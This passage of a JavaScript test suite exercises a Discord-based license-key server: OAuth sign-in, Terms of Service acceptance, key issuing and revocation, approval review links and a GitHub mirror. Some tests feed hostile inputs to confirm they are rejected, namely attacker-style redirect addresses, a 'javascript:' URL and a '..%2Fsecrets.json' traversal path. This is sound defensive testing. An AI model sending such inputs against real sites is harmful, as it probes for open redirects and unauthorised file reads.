  const dev = spawn(process.execPath, [...wrangler, "dev", "--local", "--ip", "127.0.0.1", "--port", String(port), "--persist-to", dir,
    "--env-file", join(tmp, name + ".env"), "--show-interactive-dev-session=false"], { cwd: root, env, stdio: ["ignore", "pipe", "pipe"] });
  let log = ""; dev.stdout.on("data", (d) => log += d); dev.stderr.on("data", (d) => log += d);
  workerLog = () => log;
  workers.push(dev);
  BASE = `http://127.0.0.1:${port}`;
  for (let i = 0; ; i++) {
    try { if ((await fetch(BASE + "/discord/ready")).ok) return; } catch {}
    if (i > 120) throw new Error("wrangler dev didn't start:\n" + log);
    await new Promise((r) => setTimeout(r, 500));
  }
}
// On Windows, killing wrangler leaves its workerd child running (and holding the database files)
// for a while, so the whole process tree is stopped there.
function stopWorker(w) {
  if (process.platform !== "win32") return w.kill("SIGTERM");
  try { execFileSync("taskkill", ["/pid", String(w.pid), "/t", "/f"], { stdio: "ignore" }); } catch {}
}
await new Promise((r) => discord.listen(DISCORD_PORT, "127.0.0.1", r));

let passed = 0;
const test = async (name, fn) => {
  try { await fn(); passed++; console.log("  ok  " + name); }
  catch (e) { console.log("  FAIL " + name + "\n  worker's last output:\n" + workerLog().slice(-4000)); throw e; }
};
const get = (path, opts = {}) => fetch(BASE + path, { redirect: "manual", ...opts });
const getJson = async (path, opts) => (await get(path, opts)).json();
const rid = () => crypto.randomUUID().replace(/-/g, "");
async function verifyList(list) {
  const sig = Uint8Array.from(atob(list.sig), (c) => c.charCodeAt(0));
  assert.ok(await crypto.subtle.verify({ name: "ECDSA", hash: "SHA-256" }, publicKey, sig, new TextEncoder().encode(list.body)), "list signature verifies");
  return JSON.parse(list.body);
}
async function keyHash(key) {
  const d = await crypto.subtle.digest("SHA-256", new TextEncoder().encode("pvlt:" + key.toUpperCase().replace(/[^A-Z0-9]/g, "")));
  return Array.from(new Uint8Array(d), (b) => b.toString(16).padStart(2, "0")).join("");
}
// From 2026-11-17 a new user reads FAFO's Terms of Service after Discord, and their request (or key) comes once they
// accept. passTerms takes the page the callback answered: when it's the terms, it presses Accept and continue with the box
// ticked (unless `accept` is false) and answers that page instead; `terms` says whether the terms showed. A connection
// wrangler closed while the test read the database is tried again (as fetchOnce does further on).
// The form only goes with the nonce the terms page carried (only the browser Discord sent back has it): termsPost sends
// the one last seen for that state, or the one given (null: none).
const TERMS_FORM = '<form class="tos-form" method="post" action="/discord/terms">';
const termsNonces = new Map();
const nonceIn = (html) => (html.match(/<input type="hidden" name="nonce" value="([^"]+)">/) || [])[1];
const fetchAgain = async (url, opts, tries = 3) => { try { return await fetch(url, opts); } catch (e) { if (tries > 1 && e.cause && e.cause.code === "UND_ERR_SOCKET") return fetchAgain(url, opts, tries - 1); throw e; } };
const termsPost = (state, fields, nonce = termsNonces.get(state)) => fetchAgain(BASE + "/discord/terms", { method: "POST", redirect: "manual",
  body: new URLSearchParams({ state, ...(nonce == null ? {} : { nonce }), ...fields }) });
async function passTerms(state, res, accept = true) {
  const text = await res.text(), terms = text.includes(TERMS_FORM);
  if (terms) termsNonces.set(state, nonceIn(text));
  if (!terms || !accept) return { page: new Response(text, { status: res.status, headers: res.headers }), terms };
  return { page: await termsPost(state, { agree: "1", action: "accept" }), terms };
}
// Runs the browser half: /discord/start, then Discord sends the user back with `code` (then the terms, for a new user).
async function signIn(r, code, extra = "", { accept = true } = {}) {
  const start = await fetchAgain(BASE + "/discord/start?r=" + r, { redirect: "manual" });
  assert.equal(start.status, 302);
  const loc = new URL(start.headers.get("location"));
  const state = loc.searchParams.get("state");
  return { loc, state, ...await passTerms(state, await fetchAgain(`${BASE}/discord/callback?state=${encodeURIComponent(state)}${code ? "&code=" + code : ""}${extra}`, { redirect: "manual" }), accept) };
}
const admin = (path, body) => fetch(BASE + path, { method: body ? "POST" : "GET", headers: { authorization: "Bearer test-admin-token", "content-type": "application/json" }, body: body && JSON.stringify(body) });
// ctx.waitUntil runs a webhook post — and the UPDATE that records its message id — in the background on the real workerd
// runtime, which can't be flushed, so a fixed sleep before asserting on webhookPosts/webhookEdits races it. These poll an
// observable side effect instead (no change to the worker).
const waitFor = async (fn, label = "a condition", { timeout = 10000, interval = 20 } = {}) => {
  const end = Date.now() + timeout;
  for (;;) {
    const v = await fn();
    if (v) return v;
    if (Date.now() >= end) throw new Error("timed out waiting for " + label);
    await new Promise((ok) => setTimeout(ok, interval));
  }
};
// Wait until a webhook post past `before` has landed, and return the first new one.
const waitPost = async (before, label = "a webhook post") => { await waitFor(() => webhookPosts.length > before, label); return webhookPosts[before]; };
const waitEdit = (match, label = "a webhook edit") => waitFor(() => webhookEdits.find((e) => match.test(e.content)), label);
// Wait until the offered collecting key's row has its webhook_message_id recorded, so a re-offer dedups deterministically
// instead of racing the background UPDATE (submitKeyPost re-posts while that id is null).
const waitKeyPosted = (pub) => waitFor(async () => {
  const d = await (await admin("/admin/submissions")).json();
  return (d.keys || []).some((k) => k.pub === pub && k.webhook_message_id);
}, "the collecting key's webhook_message_id");
// Slot CSVs reach the channel with number cells (and any cell starting with = + - @) as ="…" Excel text.
// csvRows parses a CSV; asShown parses one and reads each ="…" cell (parts joined with &) as Excel shows it.
function csvRows(text) {
  const rows = []; let row = [], cur = "", q = false;
  for (let i = 0; i < text.length; i++) {
    const ch = text[i];
    if (q) { if (ch === '"') { if (text[i + 1] === '"') { cur += '"'; i++; } else q = false; } else cur += ch; }
    else if (ch === '"') q = true;
    else if (ch === ",") { row.push(cur); cur = ""; }
    else if (ch === "\n" || ch === "\r") { if (ch === "\r" && text[i + 1] === "\n") i++; row.push(cur); rows.push(row); row = []; cur = ""; }
    else cur += ch;
  }
  if (cur || row.length) { row.push(cur); rows.push(row); }
  return rows;
}
const EXCEL_STRINGS = /^=(?:"(?:[^"]|"")*")(?:&"(?:[^"]|"")*")*$/;
const shown = (v) => EXCEL_STRINGS.test(v) ? [...v.slice(1).matchAll(/"((?:[^"]|"")*)"/g)].map((m) => m[1].replace(/""/g, '"')).join("") : v;
const asShown = (text) => csvRows(text).map((r) => r.map(shown));
// A batch's files other than the AYCD lists (2026-10-06+) and Shikari CSVs (2026-10-09+), those lists parsed, and the
// Shikari files.
const plain = (m) => m.files.filter((f) => !f.name.endsWith("-aycd.json") && !f.name.endsWith("-shikari.csv"));
const aycdOf = (m) => m.files.filter((f) => f.name.endsWith("-aycd.json")).map((f) => JSON.parse(f.text));
const shikariOf = (m) => m.files.filter((f) => f.name.endsWith("-shikari.csv"));
const cellT = (v) => /[",\n\r]/.test(v) ? `"${v.replace(/"/g, '""')}"` : v;

try {
  console.log("Automatic mode");
  await startWorker("auto", WORKER_PORT, ["REQUIRE_APPROVAL=", `REQUIRED_GUILD_ID=${GUILD}`, "REQUIRED_GUILD_INVITE=https://discord.gg/Sample123", "MIN_ACCOUNT_AGE_DAYS=30"]);
  let aliceKey, firstIssued;
  await test("ready reports configured", async () => assert.deepEqual(await getJson("/discord/ready"), { ready: true }));
  // A copy of GitHub's files for networks that block raw.githubusercontent.com (app 1.9.83+).
  await test("mirror: update.json, a page and licenses.json come as GitHub has them", async () => {
    mirrorHits.length = 0;
    const u = await get("/mirror/update.json?t=123");
    assert.equal(u.status, 200);
    assert.deepEqual(await u.json(), MIRROR_UPDATE);
    assert.match(u.headers.get("content-type"), /^application\/json/);
    assert.equal(u.headers.get("access-control-allow-origin"), "*");
    assert.equal(u.headers.get("cache-control"), "no-store");
    const p = await get("/mirror/index-1.9.99.html");
    assert.equal(p.status, 200);
    assert.equal(await p.text(), MIRROR_PAGE);
    assert.match(p.headers.get("content-type"), /^text\/plain/);
    assert.equal(p.headers.get("x-content-type-options"), "nosniff");
    const l = await get("/mirror/licenses.json");
    assert.deepEqual(await l.json(), ghList);
    assert.deepEqual(mirrorHits, ["/mirror-src/update.json", "/mirror-src/index-1.9.99.html", "/mirror-src/licenses.json"], "fetched by name only, without the query");
  });
  await test("mirror: a page GitHub doesn't have is 404, a GitHub error is 502", async () => {
    const a = await get("/mirror/index-1.9.98.html");
    assert.equal(a.status, 404);
    assert.equal(a.headers.get("cache-control"), "no-store");
    assert.equal((await get("/mirror/index-9.9.9.html")).status, 502);
  });
  await test("mirror: nothing but those files, and only GET", async () => {
    mirrorHits.length = 0;
    for (const p of ["/mirror/licenses.json.js", "/mirror/index-1.9.99.html.js", "/mirror/index-1.9.html", "/mirror/README.md", "/mirror/..%2Fsecrets.json",
      "/mirror/license-worker/src/index.js", "/mirror/", "/mirror/update.json/x", "/mirror/UPDATE.JSON", "/mirror/index-1.9.99.htm"]) {
      assert.equal((await get(p)).status, 404, p);
    }
    assert.equal((await get("/mirror/update.json", { method: "POST", body: "{}" })).status, 404);
    assert.deepEqual(mirrorHits, [], "GitHub wasn't asked for any of them");
  });
  await test("empty list is signed", async () => {
    const b = await verifyList(await getJson("/licenses"));
    assert.deepEqual(b.keys, []); firstIssued = b.issued;
  });
  await test("start rejects a bad request id", async () => assert.equal((await get("/discord/start?r=short")).status, 400));
  await test("start redirects to Discord with state, scopes and callback", async () => {
    const r = rid();
    const res = await get("/discord/start?r=" + r);
    const loc = new URL(res.headers.get("location"));
    assert.equal(loc.origin + loc.pathname, "https://discord.com/oauth2/authorize");
    assert.equal(loc.searchParams.get("client_id"), "test-client");
    assert.equal(loc.searchParams.get("redirect_uri"), BASE + "/discord/callback");
    assert.equal(loc.searchParams.get("scope"), "identify guilds");
    assert.ok(loc.searchParams.get("state").length >= 30);
    assert.deepEqual(await getJson("/discord/status/" + r), { status: "pending" });
  });
  await test("sign-in issues a key the app can pick up", async () => {
    const r = rid();
    const { page, terms } = await signIn(r, "alice");
    assert.equal(terms, true, "a new user accepted the Terms of Service first");
    assert.equal(page.status, 200);
    const html = await page.text();
    const s = await getJson("/discord/status/" + r);
    assert.equal(s.status, "issued");
    assert.equal(s.username, "alice");
    assert.match(s.key, /^PVLT(-[A-Z0-9]{4}){4}$/);
    assert.ok(html.includes(s.key), "callback page shows the key");
    const b = await verifyList(s.list);
    assert.deepEqual(b.keys.map((k) => k.h), [await keyHash(s.key)]);
    assert.ok(b.issued > firstIssued, "a changed list has a later issued time");
    aliceKey = s.key;
  });
  await test("owner's channel is told about the new key (without the key)", async () => {
    await new Promise((r) => setTimeout(r, 300));
    assert.equal(webhookPosts.length, 1);
    assert.match(webhookPosts[0].content, /@alice/);
    assert.ok(!webhookPosts[0].content.includes(aliceKey));
    assert.ok(!webhookPosts[0].content.includes("<@"), "no NOTIFY_USER_ID, no ping");
    assert.deepEqual(webhookPosts[0].allowed_mentions, { parse: [] });
    // With approval off there's no request to see the Terms of Service on: the notice says when they were accepted.
    assert.match(webhookPosts[0].content, new RegExp(`^🔑 New FAFO license issued to \\*\\*@alice\\*\\* \\(Discord ID ${USERS.alice.id}\\)\\.\\nAccepted the Terms of Service \\(November 13, 2026 version\\) on [A-Z][a-z]{2} \\d{1,2}, \\d{4}, \\d{1,2}:\\d\\d [AP]M E[SD]T$`));
  });
  await test("the same Discord account gets the same key again", async () => {
    const r = rid();
    assert.equal((await signIn(r, "alice")).terms, false, "never the terms again");
    const s = await getJson("/discord/status/" + r);
    assert.equal(s.key, aliceKey);
    await new Promise((r) => setTimeout(r, 300));
    assert.equal(webhookPosts.length, 1, "no second notice");
  });
  await test("reloading the callback page doesn't redo anything", async () => {
    const r = rid();
    const { state } = await signIn(r, "bob");
    const again = await get(`/discord/callback?state=${state}&code=bob`);
    assert.equal(again.status, 200);
    const html = await again.text();
    assert.match(html, /all set/);
    assert.match(html, /<title>FAFO · You&#39;re all set<\/title>/); assert.match(html, /<h1><span class="sr">FAFO ACO<\/span><svg class="logo-svg"/); assert.doesNotMatch(html, /Bruno/);
    assert.match(html, /Go back to FAFO/); assert.doesNotMatch(html, /Orbit/);
    const b = await verifyList(await getJson("/licenses"));
    assert.equal(b.keys.length, 2);
  });
  await test("a list with no changes isn't re-signed", async () => {
    const a = await getJson("/licenses"), b = await getJson("/licenses");
    assert.equal(a.body, b.body); assert.equal(a.sig, b.sig);
  });
  // From page 1.9.111 the web version sends its address (`web`), so the page Discord sends the buyer back to takes them
  // back to FAFO there; any other value is ignored, and the desktop app's sign-in is as before.
  const webSignIn = async (r, code, web, extra = "", { accept = true } = {}) => {
    const start = await fetchAgain(BASE + "/discord/start?r=" + r + "&web=" + encodeURIComponent(web), { redirect: "manual" });
    assert.equal(start.status, 302);
    const loc = new URL(start.headers.get("location"));
    const state = loc.searchParams.get("state");
    return { loc, state, ...await passTerms(state, await fetchAgain(`${BASE}/discord/callback?state=${encodeURIComponent(state)}${code ? "&code=" + code : ""}${extra}`, { redirect: "manual" }), accept) };
  };
  await test("a sign-in from the web version offers Back to FAFO on its address", async () => {
    const r = rid();
    const { loc, state, page } = await webSignIn(r, "alice", "https://app.fafoaco.com");
    assert.equal(loc.searchParams.get("redirect_uri"), BASE + "/discord/callback", "Discord sends it back as before");
    assert.match(state, /\.w0$/);
    assert.equal(page.status, 200);
    const html = await page.text();
    assert.match(html, /You&#39;re all set/); assert.match(html, /your master password opens your vault there, or you choose one if you&#39;re new/);
    assert.match(html, /<button class="go" id="back" type="button">Back to FAFO<\/button>/);
    assert.ok(html.includes('location.replace("https://app.fafoaco.com/")'), "opens the web version it came from");
    assert.ok(html.includes("history.length < 2"), "a tab FAFO didn't open (one page of history) goes to FAFO rather than closing");
    assert.match(html, /Signed in from the Discord app or another browser\? Go back to FAFO there\./);
    assert.ok(html.includes(aliceKey), "still shows the key");
    const s = await getJson("/discord/status/" + r);
    assert.equal(s.status, "issued"); assert.equal(s.key, aliceKey);
    const again = await (await get(`/discord/callback?state=${encodeURIComponent(state)}&code=alice`)).text();
    assert.match(again, /Back to FAFO/); assert.match(again, /FAFO has your key/);
  });
  await test("the old web address gets its own way back, and anything else is ignored", async () => {
    const old = await webSignIn(rid(), "alice", "https://app.orbit-app.workers.dev");
    assert.match(old.state, /\.w1$/);
    assert.ok((await old.page.text()).includes('location.replace("https://app.orbit-app.workers.dev/")'));
    for (const web of ["https://evil.example", "https://app.fafoaco.com.evil.example", "javascript:alert(1)", ""]) {
      const x = await webSignIn(rid(), "alice", web);
      assert.doesNotMatch(x.state, /\./, web);
      const html = await x.page.text();
      assert.doesNotMatch(html, /Back to FAFO/, web); assert.match(html, /Go back to FAFO\. It activates by itself/, web);
    }
    const desk = await signIn(rid(), "alice");
    assert.doesNotMatch(await desk.page.text(), /Back to FAFO|<script/, "the desktop app's page is as before");
  });
  await test("a cancelled web sign-in also offers the way back", async () => {
    const r = rid();
    const { page } = await webSignIn(r, "", "https://app.fafoaco.com", "&error=access_denied");
    assert.equal(page.status, 400);
    const html = await page.text();
    assert.match(html, /Sign-in cancelled/); assert.match(html, /Back to FAFO/);
    assert.equal((await getJson("/discord/status/" + r)).status, "error");
  });
  await test("a web sign-in's page loaded again (a phone reloading the tab) keeps the way back", async () => {
    const r = rid();
    const { state } = await webSignIn(r, "", "https://app.fafoaco.com", "&error=access_denied");
    const again = await (await get(`/discord/callback?state=${encodeURIComponent(state)}&error=access_denied`)).text();
    assert.match(again, /Something went wrong/); assert.match(again, /Back to FAFO/);
    // Another state with the same ending: its first character changed (never to the one it had: a state is random base64url).
    const gone = await (await get(`/discord/callback?state=${encodeURIComponent(state.replace(/^./, (c) => c === "x" ? "y" : "x"))}&code=alice`)).text();
    assert.match(gone, /This sign-in expired/); assert.match(gone, /Back to FAFO/, "the address still says where it came from");
    const desk = await get(`/discord/callback?state=nope&code=alice`);
    assert.doesNotMatch(await desk.text(), /Back to FAFO/);
  });
  await test("cancelled sign-in reports an error to the app", async () => {
    const r = rid();
    const { page } = await signIn(r, "", "&error=access_denied");
    assert.equal(page.status, 400);
    const s = await getJson("/discord/status/" + r);
    assert.equal(s.status, "error"); assert.match(s.error, /cancelled/);
  });
  await test("bad code from Discord is an error", async () => {
    const r = rid();
    const { page } = await signIn(r, "nobody");
    assert.equal(page.status, 502);
    assert.equal((await getJson("/discord/status/" + r)).status, "error");
  });
  await test("bots are turned away", async () => {
    const r = rid(); const { terms } = await signIn(r, "robot");
    assert.equal(terms, false, "before the Terms of Service");
    const s = await getJson("/discord/status/" + r);
    assert.equal(s.status, "error"); assert.match(s.error, /Bot/);
  });
  await test("accounts younger than MIN_ACCOUNT_AGE_DAYS are turned away", async () => {
    const r = rid(); const { terms } = await signIn(r, "fresh");
    assert.equal(terms, false, "before the Terms of Service");
    const s = await getJson("/discord/status/" + r);
    assert.equal(s.status, "error"); assert.match(s.error, /30 days/);
  });
  // The server tests' sign-ins go an hour back once done, so the tests after keep their room under 20 starts an hour from this address.
  const autoSql = (cmd, tries = 5) => {
    try { return execFileSync(process.execPath, [...wrangler, "d1", "execute", "orbit-license", "--local", "--persist-to", join(tmp, "auto"), "--command", cmd, "--json"], { cwd: root, env, stdio: "pipe" }); }
    catch (e) {
      if (tries > 1 && /SQLITE_BUSY|database is locked/.test(String(e.stderr || "") + String(e.stdout || ""))) { execFileSync("sleep", ["1"]); return autoSql(cmd, tries - 1); }
      throw e;
    }
  };
  const hourBack = (r) => autoSql(`UPDATE requests SET created_at = created_at - 3600000 WHERE r = '${r}'`);
  await test("non-members of REQUIRED_GUILD_ID are turned away", async () => {
    const r = rid(); const { terms, page: pg } = await signIn(r, "outsider");
    assert.equal(terms, false, "before the Terms of Service");
    assert.equal(pg.status, 403);
    const html = await pg.text();
    assert.match(html, /<h2>Join the server first<\/h2>/);
    assert.match(html, /You need to be a member of FAFO&#39;s ACO server on Discord to get a key\. Join it, then click Continue with Discord in FAFO again\./);
    assert.match(html, /<a class="join" href="https:\/\/discord\.gg\/Sample123" target="_blank" rel="noopener noreferrer">Join FAFO's ACO<\/a>/);
    assert.match(html, /Already joined\? Go back to FAFO and click Continue with Discord again\./);
    const s = await getJson("/discord/status/" + r);
    assert.equal(s.status, "error"); assert.match(s.error, /member of FAFO's ACO server/);
    hourBack(r);
  });
  await test("only new users must be in the server: a key holder who left gets their key back", async () => {
    const was = USERS.alice.guilds; USERS.alice.guilds = ["123"];
    try {
      const r = rid(); const { terms, page: pg } = await signIn(r, "alice");
      assert.equal(terms, false); assert.match(await pg.text(), /all set/);
      const s = await getJson("/discord/status/" + r);
      assert.equal(s.status, "issued"); assert.equal(s.username, "alice");
      hourBack(r);
    } finally { USERS.alice.guilds = was; }
  });
  await test("the Join page loaded again (back from joining) is the same page, with its button", async () => {
    const r = rid(); const { state } = await signIn(r, "outsider");
    const again = await get(`/discord/callback?state=${encodeURIComponent(state)}&code=outsider`);
    assert.equal(again.status, 403);
    const html = await again.text();
    assert.match(html, /<h2>Join the server first<\/h2>/); assert.match(html, /class="join" href="https:\/\/discord\.gg\/Sample123"/);
    hourBack(r);
  });
  await test("a declined account outside the server is told it was declined, not to join", async () => {
    autoSql(`INSERT INTO applications (discord_id, username, review_token, created_at, status) VALUES ('${USERS.outsider.id}', 'outsider', 'x', 0, 'denied')`);
    try {
      const r = rid(); const { terms, page: pg } = await signIn(r, "outsider");
      assert.equal(terms, false);
      const html = await pg.text();
      assert.match(html, /Request declined/); assert.doesNotMatch(html, /Join the server first|class="join"/);
      hourBack(r);
    } finally { autoSql(`DELETE FROM applications WHERE discord_id = '${USERS.outsider.id}'`); }
  });
  await test("a server list Discord doesn't give is a failed sign-in, not 'join first'", async () => {
    const r = rid(); const { terms, page: pg } = await signIn(r, "gfail");
    assert.equal(terms, false); assert.equal(pg.status, 502);
    const html = await pg.text();
    assert.match(html, /Sign-in failed/); assert.doesNotMatch(html, /Join the server first/);
    const s = await getJson("/discord/status/" + r);
    assert.equal(s.status, "error"); assert.match(s.error, /Couldn't check your Discord servers/);
    hourBack(r);
  });
  await test("unknown state and unknown request id", async () => {
    assert.equal((await get("/discord/callback?state=nope&code=alice")).status, 400);
    assert.equal((await get("/discord/status/" + rid())).status, 404);
  });
  await test("admin needs the token", async () => {
    assert.equal((await get("/admin/licenses")).status, 401);
    assert.equal((await get("/admin/licenses", { headers: { authorization: "Bearer wrong" } })).status, 401);
  });
  await test("admin lists issued keys", async () => {
    const { licenses } = await (await admin("/admin/licenses")).json();
    assert.deepEqual(licenses.map((l) => l.username).sort(), ["alice", "bob"]);
  });
  await test("revoking a key removes it from the signed list", async () => {
    const before = await verifyList(await getJson("/licenses"));
    assert.deepEqual(await (await admin("/admin/revoke", { key: aliceKey.toLowerCase() })).json(), { ok: true, changed: 1 });
    const after = await verifyList(await getJson("/licenses"));
    assert.ok(!after.keys.some((k) => k.h === before.keys[0].h));
    assert.equal(after.keys.length, 1);
    assert.ok(after.issued > before.issued);
  });
  await test("a revoked account can't get its key back by signing in", async () => {
    const r = rid(); const { page } = await signIn(r, "alice");
    assert.equal(page.status, 403);
    const s = await getJson("/discord/status/" + r);
    assert.equal(s.status, "error"); assert.match(s.error, /turned off/);
  });
  await test("restoring a key puts it back", async () => {
    await admin("/admin/restore", { discord_id: USERS.alice.id });
    const b = await verifyList(await getJson("/licenses"));
    const h = await keyHash(aliceKey);
    assert.ok(b.keys.some((k) => k.h === h));
    assert.equal(b.keys.length, 2);
  });
  await test("too many starts from one address are refused", async () => {
    let last;
    for (let i = 0; i < 25; i++) last = await get("/discord/start?r=" + rid());
    assert.equal(last.status, 429);
  });

  console.log("\nApproval mode");
  await startWorker("approval", APPROVAL_PORT, ["REQUIRE_APPROVAL=true", "REQUIRED_GUILD_ID=", "MIN_ACCOUNT_AGE_DAYS=0", `NOTIFY_USER_ID=${OWNER}, not-an-id, ${OWNER}`]);
  webhookPosts.length = 0;
  let carolR, carolLink, carolKey;
  const reviewPost = (link, action, t) => fetch(link.split("?")[0], { method: "POST", redirect: "manual",
    body: new URLSearchParams({ t: t ?? new URL(link).searchParams.get("t"), action }) });
  const linkIn = (content) => (content.match(/\((http[^)]+\/review\/[^)]+)\)/) || [])[1];
  await test("sign-in creates a request instead of a key", async () => {
    carolR = rid();
    const { page } = await signIn(carolR, "carol");
    assert.equal(page.status, 200);
    assert.match(await page.text(), /Request sent/);
    const s = await getJson("/discord/status/" + carolR);
    assert.equal(s.status, "review"); assert.match(s.error, /approves/);
    assert.equal(s.key, undefined);
    assert.deepEqual((await verifyList(await getJson("/licenses"))).keys, []);
  });
  await test("a web sign-in waiting for approval says so, with the way back", async () => {
    await new Promise((r) => setTimeout(r, 300));
    const before = webhookPosts.length, r = rid();
    const start = await get("/discord/start?r=" + r + "&web=" + encodeURIComponent("https://app.fafoaco.com"));
    const state = new URL(start.headers.get("location")).searchParams.get("state");
    const html = await (await get(`/discord/callback?state=${encodeURIComponent(state)}&code=carol`)).text();
    assert.match(html, /Request sent/); assert.match(html, /approves new accounts by hand/); assert.match(html, /Back to FAFO/);
    assert.equal((await getJson("/discord/status/" + r)).status, "review");
    await new Promise((r) => setTimeout(r, 300));
    assert.equal(webhookPosts.length, before, "asking again doesn't post again");
    // Later tests on this database use up the hour's sign-ins from this address: this one doesn't count toward them.
    execFileSync(process.execPath, [...wrangler, "d1", "execute", "orbit-license", "--local", "--persist-to", join(tmp, "approval"), "--command",
      `UPDATE requests SET created_at = created_at - 7200000 WHERE r = '${r}'`], { cwd: root, env, stdio: "pipe" });
    // Its page reloaded two hours on (still waiting for the seller) isn't "expired".
    // The connection may have closed while the database was read: tried once more then (as fetchOnce does further on).
    const again = () => get(`/discord/callback?state=${encodeURIComponent(state)}&code=carol`);
    const later = await (await again().catch(again)).text();
    assert.match(later, /Request sent/); assert.doesNotMatch(later, /expired/); assert.match(later, /Back to FAFO/);
  });
  await test("the request is posted to the owner's channel with a review link", async () => {
    await new Promise((r) => setTimeout(r, 300));
    assert.equal(webhookPosts.length, 1);
    const m = webhookPosts[0];
    assert.equal(m.wait, "true"); assert.equal(m.flags, 4);
    assert.match(m.content, /New FAFO key request/);
    assert.match(m.content, /@carol\\_x/, "username markdown is escaped");
    assert.match(m.content, new RegExp("Discord ID " + USERS.carol.id));
    assert.ok(m.content.startsWith(`<@${OWNER}> 📝`), "NOTIFY_USER_ID is pinged first: " + m.content);
    assert.deepEqual(m.allowed_mentions, { parse: [], users: [OWNER] }, "and nobody else can be");
    carolLink = linkIn(m.content);
    assert.ok(carolLink.startsWith(BASE + "/review/" + USERS.carol.id + "?t="));
  });
  await test("signing in again while waiting doesn't post again", async () => {
    const r = rid(); await signIn(r, "carol");
    assert.equal((await getJson("/discord/status/" + r)).status, "review");
    await new Promise((r) => setTimeout(r, 300));
    assert.equal(webhookPosts.length, 1);
  });
  await test("the review page shows the request and changes nothing by itself", async () => {
    const res = await fetch(carolLink);
    assert.equal(res.status, 200);
    const html = await res.text();
    assert.match(html, /@carol_x/); assert.match(html, /Waiting for your decision/);
    assert.doesNotMatch(html, /PVLT-/, "no key before approval");
    assert.match(html, /value="approve"/); assert.match(html, /value="deny"/);
    assert.equal((await getJson("/discord/status/" + carolR)).status, "review");
  });
  await test("a wrong or missing review token is refused", async () => {
    assert.equal((await fetch(carolLink.replace(/t=[^&]+/, "t=wrong"))).status, 404);
    assert.equal((await fetch(BASE + "/review/" + USERS.carol.id)).status, 404);
    assert.equal((await reviewPost(carolLink, "approve", "wrong")).status, 404);
    assert.equal((await getJson("/discord/status/" + carolR)).status, "review");
  });
  await test("approving issues the key, and the waiting app picks it up", async () => {
    const res = await reviewPost(carolLink, "approve");
    assert.equal(res.status, 200); assert.match(await res.text(), /Approved/);
    const s = await getJson("/discord/status/" + carolR);
    assert.equal(s.status, "issued"); assert.match(s.key, /^PVLT-/);
    assert.ok((await (await fetch(carolLink)).text()).includes(s.key), "review page shows the key once approved");
    const b = await verifyList(s.list);
    assert.deepEqual(b.keys.map((k) => k.h), [await keyHash(s.key)]);
    carolKey = s.key;
  });
  await test("the channel message is updated with the decision", async () => {
    await new Promise((r) => setTimeout(r, 300));
    assert.equal(webhookEdits.length, 1);
    assert.equal(webhookEdits[0].id, webhookPosts[0].id);
    assert.match(webhookEdits[0].content, /Approved/);
    assert.equal(linkIn(webhookEdits[0].content), carolLink, "link still there to change the decision");
    assert.equal(webhookPosts.length, 1, "no separate 'key issued' notice");
    assert.ok(!webhookEdits[0].content.includes("<@"), "a decision doesn't ping again");
    assert.deepEqual(webhookEdits[0].allowed_mentions, { parse: [] });
  });
  await test("once approved, signing in gives the key straight away", async () => {
    const r = rid(); await signIn(r, "carol");
    const s = await getJson("/discord/status/" + r);
    assert.equal(s.status, "issued"); assert.equal(s.key, carolKey);
  });
  let daveR, daveLink;
  await test("denying tells the app the request was declined", async () => {
    daveR = rid(); await signIn(daveR, "dave");
    await new Promise((r) => setTimeout(r, 300));
    daveLink = linkIn(webhookPosts[1].content);
    const res = await reviewPost(daveLink, "deny");
    assert.match(await res.text(), /Denied/);
    const s = await getJson("/discord/status/" + daveR);
    assert.equal(s.status, "error"); assert.match(s.error, /declined/);
    await new Promise((r) => setTimeout(r, 300));
    assert.match(webhookEdits.at(-1).content, /Denied/);
  });
  await test("a denied account signing in again is told, without a new post", async () => {
    const r = rid(); const { page } = await signIn(r, "dave");
    assert.equal(page.status, 403);
    assert.match((await getJson("/discord/status/" + r)).error, /declined/);
    await new Promise((r) => setTimeout(r, 300));
    assert.equal(webhookPosts.length, 2);
  });
  await test("changing a denial to approval issues the key", async () => {
    await reviewPost(daveLink, "approve");
    const r = rid(); await signIn(r, "dave");
    assert.equal((await getJson("/discord/status/" + r)).status, "issued");
  });
  await test("denying after approval turns the key off", async () => {
    await reviewPost(carolLink, "deny");
    const b = await verifyList(await getJson("/licenses"));
    const h = await keyHash(carolKey);
    assert.ok(!b.keys.some((k) => k.h === h));
    const r = rid(); const { page } = await signIn(r, "carol");
    assert.equal(page.status, 403);
    assert.match((await getJson("/discord/status/" + r)).error, /declined/);
    assert.doesNotMatch(await (await fetch(carolLink)).text(), /PVLT-/, "no key once denied");
  });
  await test("admin lists requests and decisions, with working review links", async () => {
    const { applications } = await (await admin("/admin/applications")).json();
    assert.deepEqual(applications.map((a) => [a.username, a.status]).sort(), [["carol_x", "denied"], ["dave", "approved"]]);
    const dave = applications.find((a) => a.username === "dave");
    assert.equal(dave.review_token, undefined);
    assert.equal(dave.review_url, daveLink);
    assert.equal((await fetch(dave.review_url)).status, 200);
  });
  await test("a request whose channel post failed is posted again on the next sign-in", async () => {
    const before = webhookPosts.length;
    webhookFail.push(500);
    const r1 = rid(); await signIn(r1, "erin");
    await new Promise((r) => setTimeout(r, 500));
    assert.equal(webhookPosts.length, before, "first post failed");
    assert.equal((await getJson("/discord/status/" + r1)).status, "review");
    const r2 = rid(); await signIn(r2, "erin");
    await new Promise((r) => setTimeout(r, 500));
    assert.equal(webhookPosts.length, before + 1);
    assert.match(webhookPosts.at(-1).content, /@erin/);
    const r3 = rid(); await signIn(r3, "erin");
    await new Promise((r) => setTimeout(r, 500));
    assert.equal(webhookPosts.length, before + 1, "not posted again once it went through");
  });
  await test("a rate-limited post waits as Discord asks and goes through", async () => {
    const before = webhookPosts.length;
    webhookFail.push(429);
    await signIn(rid(), "gina");
    await new Promise((r) => setTimeout(r, 1500));
    assert.equal(webhookPosts.length, before + 1);
    assert.match(webhookPosts.at(-1).content, /@gina/);
  });
  await test("denying someone before they had a key", async () => {
    const erinLink = linkIn(webhookPosts.find((m) => /@erin/.test(m.content)).content);
    await reviewPost(erinLink, "deny");
    const r = rid(); const { page } = await signIn(r, "erin");
    assert.equal(page.status, 403);
  });

  // FAFO's Terms of Service before a key request (2026-11-17, the owner: "Before a key is issue, I want users to read the
  // terms and conditions, accepts it then a key will be generated for them to use"; "Keep approval … only new users
  // accept"). The sign-ins here are moved an hour back at the end, so later tests keep their room under 20 an hour.
  console.log("\nTerms of Service before a key request (2026-11-17)");
  const termsRs = [];
  const tRid = () => { const r = rid(); termsRs.push(r); return r; };
  const approvalSql = (cmd, tries = 10) => {
